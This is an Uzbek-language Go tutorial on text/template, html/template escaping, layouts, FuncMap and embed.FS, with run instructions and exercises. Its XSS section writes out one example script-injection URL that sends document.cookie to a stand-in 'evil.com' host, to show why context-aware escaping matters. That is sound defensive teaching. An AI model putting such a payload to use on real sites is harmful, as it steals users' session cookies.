# Kun 38: Templates va embed — `text/template`, `html/template`, `embed.FS`

## Kirish

Go backend ko'pincha JSON API qaytaradi. Lekin ba'zan **matn yoki HTML yaratish** kerak:
- email xatlari, SMS matnlari,
- server tomonda chiziladigan (SSR) veb-sahifalar, admin panellar,
- konfiguratsiya fayllari, kod generatsiyasi (`go generate`), CLI chiqishi.

Buning uchun standart kutubxonada **shablon (template) dvigateli** bor. Bugun:
1. `text/template` — oddiy matn.
2. `html/template` — **XSS dan himoyalangan** HTML.
3. `embed.FS` — shablon va statik fayllarni **binar ichiga** joylash.

## Fayllar

```
day-38/
├── code.go            → demo: escape farqi, email, sayt sahifalari; -serve bayrog'i
├── funcs.go           → FuncMap: upper, add, som, date; Go sana formati
├── render.go          → //go:embed, Renderer (layout + sahifa), bufer orqali render, static fayllar
├── web.go             → Book, Site, handler'lar (/, /books/{id}, /search)
├── email.go           → text/template bilan buyurtma emaili, template.Must
├── templates/
│   ├── layout.html    → umumiy ramka: define, block, template
│   ├── index.html     → range, if/else, pipe, len
│   ├── book.html      → with, $, lt/ge, else if
│   ├── search.html    → XSS: HTML / URL / JS kontekstlari
│   └── order_email.txt→ {{- -}} bo'shliqlarni kesish
└── static/style.css   → embed qilingan CSS
```

```bash
cd day-38
go run .            # terminal demo
go run . -serve     # brauzerda: http://localhost:8080
go test -v ./...
```

---

## 1. Shablon sintaksisi (`text/template` va `html/template` uchun BIR XIL)

Hamma narsa `{{ }}` ichida ("actions"). Qolgan matn shundayligicha chiqadi.

| Sintaksis | Ma'nosi |
|-----------|---------|
| `{{.}}` | Joriy qiymat ("nuqta") |
| `{{.Title}}` | Maydon yoki **metod** (`{{.Total}}` — `Total()` metodini chaqiradi) |
| `{{.Book.Author}}` | Ichma-ich maydon |
| `{{/* izoh */}}` | Izoh — natijaga chiqmaydi |
| `{{- ... -}}` | Chap/o'ng tomondagi bo'shliq va yangi qatorlarni **kesish** |
| `{{$x := .Price}}` | O'zgaruvchi |
| `{{$}}` | **Eng tashqi** ma'lumot (range/with ichida ham) |

### Shartlar

```
{{if .Books}} ... {{else if .Query}} ... {{else}} ... {{end}}
```
**"Bo'sh" qiymatlar false:** `false`, `0`, `""`, `nil`, bo'sh slice/map.

Taqqoslash funksiyalari (operator emas, **funksiya**!):

| Funksiya | Ma'nosi | Misol |
|----------|---------|-------|
| `eq` | `==` | `{{if eq .Role "admin"}}` |
| `ne` | `!=` | |
| `lt`, `le` | `<`, `<=` | `{{if lt .Price 50000}}` |
| `gt`, `ge` | `>`, `>=` | |
| `and`, `or`, `not` | mantiqiy | `{{if and .A (not .B)}}` |

### Tsikl

```
{{range .Books}} {{.Title}} {{end}}                 — ichkarida "." = element
{{range $i, $b := .Books}} {{$i}}: {{$b.Title}} {{end}} — indeks + element
{{range .Books}} ... {{else}} bo'sh {{end}}          — bo'sh bo'lsa else
```
Map ustida `range` — kalitlar **tartiblangan** holda (Go map tartibsiz, lekin shablon tartiblaydi).

### `with` — nil tekshirish + kontekstni o'zgartirish

```
{{with .Book}}
  <h1>{{.Title}}</h1>   ← "." endi .Book
  {{$.Year}}            ← tashqi ma'lumotga $ orqali
{{end}}
```

### Pipe (quvur) `|`

```
{{.Author | upper}}           ≡ {{upper .Author}}
{{.Price | printf "%08d"}}    ≡ {{printf "%08d" .Price}}
```
Chapdagi natija o'ngdagi funksiyaga **oxirgi argument** bo'lib uzatiladi (Unix `|` kabi).

### Builtin funksiyalar
`len`, `index` (`{{index .Tags 0}}`), `printf`, `print`, `println`, `slice`, `html`, `js`, `urlquery`, `call`.

---

## 2. O'z funksiyalarimiz — `FuncMap`

```go
var funcMap = map[string]any{
    "upper": strings.ToUpper,
    "add":   func(a, b int) int { return a + b },
    "som":   formatSom,
    "date":  formatDate,
}

template.New("x").Funcs(funcMap).ParseFS(...) // Funcs — Parse'dan OLDIN!
```
- Funksiya **1 ta** qiymat yoki **(qiymat, error)** qaytaradi.
- Shablonda murakkab mantiq yozmang — uni Go funksiyasiga chiqaring. Shablon — faqat **ko'rinish**.

### Go sana formati — namuna sana

```go
t.Format("02.01.2006")          // 07.12.2026
t.Format("2006-01-02 15:04:05") // 2026-12-07 14:30:00
t.Format(time.RFC3339)          // 2026-12-07T14:30:00Z
```
`YYYY-MM-DD` **emas**! Go "namuna sana"ni ishlatadi: **Mon Jan 2 15:04:05 MST 2006**.
Eslab qolish: `01/02 03:04:05PM '06 -0700` → **1, 2, 3, 4, 5, 6, 7**.

---

## 3. Layout va sahifalar: `define`, `template`, `block`

```html
<!-- layout.html -->
{{define "layout"}}
<title>{{block "title" .}}Kutubxona{{end}}</title>   ← standart qiymat bilan
<main>{{template "content" .}}</main>                ← sahifa beradi
{{end}}

<!-- index.html -->
{{define "title"}}Barcha kitoblar{{end}}
{{define "content"}} ... {{end}}
```

- `define` — nomli shablonni e'lon qiladi.
- `template "nom" .` — chaqiradi (va `.` ni uzatadi — **nuqtani unutmang!**).
- `block` = `define` + `template`: standart qiymat bilan.

⚠️ **Har sahifa uchun alohida shablon to'plami** (`map[string]*template.Template`).
Hamma fayllarni bitta shablonga yuklasak — har biri `"content"` ni e'lon qiladi va **oxirgisi qolganlarini bosib ketadi**.

### Bir marta parse, ko'p marta execute

```go
r, err := NewRenderer(content) // dastur boshida
...
t.ExecuteTemplate(&buf, "layout", data) // har so'rovda
```
- Parse — sekin, Execute — tez.
- Parse xatosi **dastur ishga tushishida** chiqadi (fail fast), foydalanuvchi so'rovida emas.
- `*template.Template` ni **parallel** Execute qilish xavfsiz.

### Avval bufer, keyin klient

```go
var buf bytes.Buffer
if err := t.ExecuteTemplate(&buf, "layout", data); err != nil {
    http.Error(w, "...", 500) // toza xato
    return
}
buf.WriteTo(w)
```
To'g'ridan-to'g'ri `w` ga yozsak va o'rtada xato chiqsa — **yarim sahifa** va **200 status** allaqachon ketgan bo'ladi.

---

## 4. `html/template` va XSS himoyasi

**XSS (Cross-Site Scripting)** — hujumchi sahifaga o'z JavaScript kodini kiritadi:
```
/search?q=<script>fetch('https://evil.com?c='+document.cookie)</script>
```
Agar sahifa `q` ni xom holda chiqarsa — boshqa foydalanuvchining brauzerida **hujumchi kodi ishlaydi** (cookie o'g'irlash, uning nomidan amallar).

### Bir xil shablon, ikki paket

```
text/template: <p>Salom, <script>alert("...")</script>!</p>              ❌
html/template: <p>Salom, &lt;script&gt;alert(&#34;...&#34;)&lt;/script&gt;!</p> ✅
```

### Kontekstga qarab escape (context-aware)

`html/template` HTML'ni **tushunadi** va qiymat **qayerga** qo'yilayotganiga qarab escape qiladi:

| Kontekst | Shablon | `<script>` natijasi |
|----------|---------|---------------------|
| HTML matn | `<h1>{{.Query}}</h1>` | `&lt;script&gt;` |
| Atribut | `value="{{.Query}}"` | `&lt;script&gt;` |
| URL | `href="/s?q={{.Query}}"` | `%3cscript%3e` |
| JavaScript | `<script>x = {{.Query}}</script>` | `"<script>"` (JSON string) |
| `javascript:` URL | `href="{{.URL}}"` | `#ZgotmplZ` (xavfli — bloklandi) |

`go run .` chiqishida uchala kontekstni ko'rasiz.

### `template.HTML` — "ishonaman, escape qilma"

```go
template.HTML("<b>qalin</b>") // shundayligicha chiqadi
```
⚠️ **Faqat o'zingiz yaratgan, 100% ishonchli** HTML uchun. Foydalanuvchi kiritgan narsani **hech qachon** `template.HTML` ga o'girmang — bu XSS ni qo'lda yoqish.

Xuddi shunday: `template.JS`, `template.URL`, `template.CSS`, `template.HTMLAttr`.

### Qoida
**HTML chiqarsangiz — faqat `html/template`.** `text/template` + `strings.ReplaceAll("<", "&lt;")` — **xavfli**: kontekstlarni (URL, JS, atribut) hisobga olmaydi.

---

## 5. `embed.FS` — fayllarni binarga joylash (Go 1.16+)

```go
import "embed"

//go:embed templates static
var content embed.FS
```

### Qoidalar
- `//go:embed` — **direktiva**, izoh emas. `//` va `go:` orasida **bo'shliq yo'q**.
- Paket darajasidagi `var` ustida.
- Yo'llar — `.go` fayl papkasiga **nisbatan**; `..` ishlatib bo'lmaydi.
- Papka berilsa — ichidagi hamma fayl (`.` va `_` bilan boshlanadiganlardan tashqari; ularni ham olish uchun `all:templates`).
- Turlar: `string` (bitta fayl), `[]byte` (bitta fayl), `embed.FS` (ko'p fayl/papka).

```go
//go:embed version.txt
var version string
```

### Nega kerak?
- **Bitta binar** — serverga faqat bitta faylni ko'chirasiz, `templates/` papkasini unutib qoldirish xavfi yo'q.
- Docker image kichik va oddiy (`FROM scratch` + binar).
- Fayllar **o'zgarmas** (read-only) — dastur ishlayotganda hech kim almashtira olmaydi.

### `fs.FS` interfeysi

`embed.FS`, `os.DirFS("dir")`, `fstest.MapFS` — hammasi `fs.FS` interfeysini bajaradi.
```go
func NewRenderer(fsys fs.FS) (*Renderer, error)
```
`fs.FS` qabul qilish:
- production'da — `embed.FS`,
- development'da — `os.DirFS(".")` (fayl o'zgarsa qayta build kerak emas),
- testda — `fstest.MapFS{...}` (xotirada soxta fayllar — `TestRender_ErrorGives500` ga qarang).

### Statik fayllar

```go
sub, _ := fs.Sub(content, "static")                              // "static/style.css" => "style.css"
mux.Handle("GET /static/", http.StripPrefix("/static", http.FileServerFS(sub)))
```

### `GET /{$}` — faqat bosh sahifa

`mux.HandleFunc("GET /", ...)` — **barcha** yo'llarni ushlaydi (`/abc` ham bosh sahifani ko'rsatadi).
`"GET /{$}"` — **faqat aynan** `/`.

---

## 6. `text/template` — email misoli

```
{{range $i, $item := .Items -}}
{{add $i 1}}. {{printf "%-22s" $item.Name}} {{$item.Qty}} x {{som $item.Price}}
{{end -}}
```
- `-}}` — o'ngdagi yangi qatorni yutadi → ortiqcha bo'sh qatorlar yo'q.
- `printf "%-22s"` — ustunlarni tekislash (Kun 1 dagi `fmt` formatlari).
- `template.Must(...)` — paket darajasida: parse xatosi bo'lsa **panic** (shablon — kod qismi, xato bo'lsa dastur ishga tushmasligi kerak).

### Paket nomlari to'qnashuvi — import alias

```go
import (
    htmltemplate "html/template"
    texttemplate "text/template"
)
```
Ikkala paket nomi ham `template`. Bitta faylda ikkalasi kerak bo'lsa — **taxallus** (alias) beriladi.

---

## Muhim qoidalar

1. ✅ HTML → **faqat `html/template`**.
2. ✅ Shablonlarni **bir marta** parse qiling (dastur boshida).
3. ✅ Avval **buferga** render, keyin klientga.
4. ✅ Murakkab mantiqni **FuncMap**/Go kodiga chiqaring; shablon — faqat ko'rinish.
5. ✅ `embed.FS` + `fs.FS` interfeysi — bitta binar va oson test.
6. ✅ Pul — **butun son** (tiyin/so'm), `float64` emas.
7. ❌ Foydalanuvchi ma'lumotini `template.HTML` ga o'girmang.
8. ❌ `{{template "content"}}` da nuqtani unutmang — `{{template "content" .}}`.

## Mashqlar

1. Sahifalash: `/?page=2` — har sahifada 2 ta kitob, "Oldingi/Keyingi" havolalari.
2. `{{template "bookCard" .}}` — kitob kartochkasini alohida "partial" shablonga chiqaring va index va search'da qayta ishlating.
3. `-dev` bayrog'i: `os.DirFS(".")` dan o'qish va **har so'rovda** qayta parse (shablonni tahrirlab, sahifani yangilash bilan ko'rish).
4. `text/template` bilan Kun 34 dagi `Book` uchun Go kodi generatsiya qiling (masalan, `String()` metodlari).
5. Qidiruv formasi uchun POST + CSRF token (yashirin `<input>`) qo'shing.

## Xulosa

- `text/template` va `html/template` — **bir xil sintaksis**, faqat `html/template` **xavfsiz** HTML beradi.
- Kontekstga qarab escape: HTML, atribut, URL, JS — har biri o'z usulida.
- `define`/`block`/`template` — layout va sahifalar; har sahifa — alohida to'plam.
- `//go:embed` — fayllar binar ichida; `fs.FS` — moslashuvchan va test qilinadigan kod.

### Keyingi qadam
Kun 39: **Zamonaviy Go** — iteratorlar (`iter.Seq`, range-over-func), `slices`, `maps`, `cmp`, `min`/`max`/`clear`.
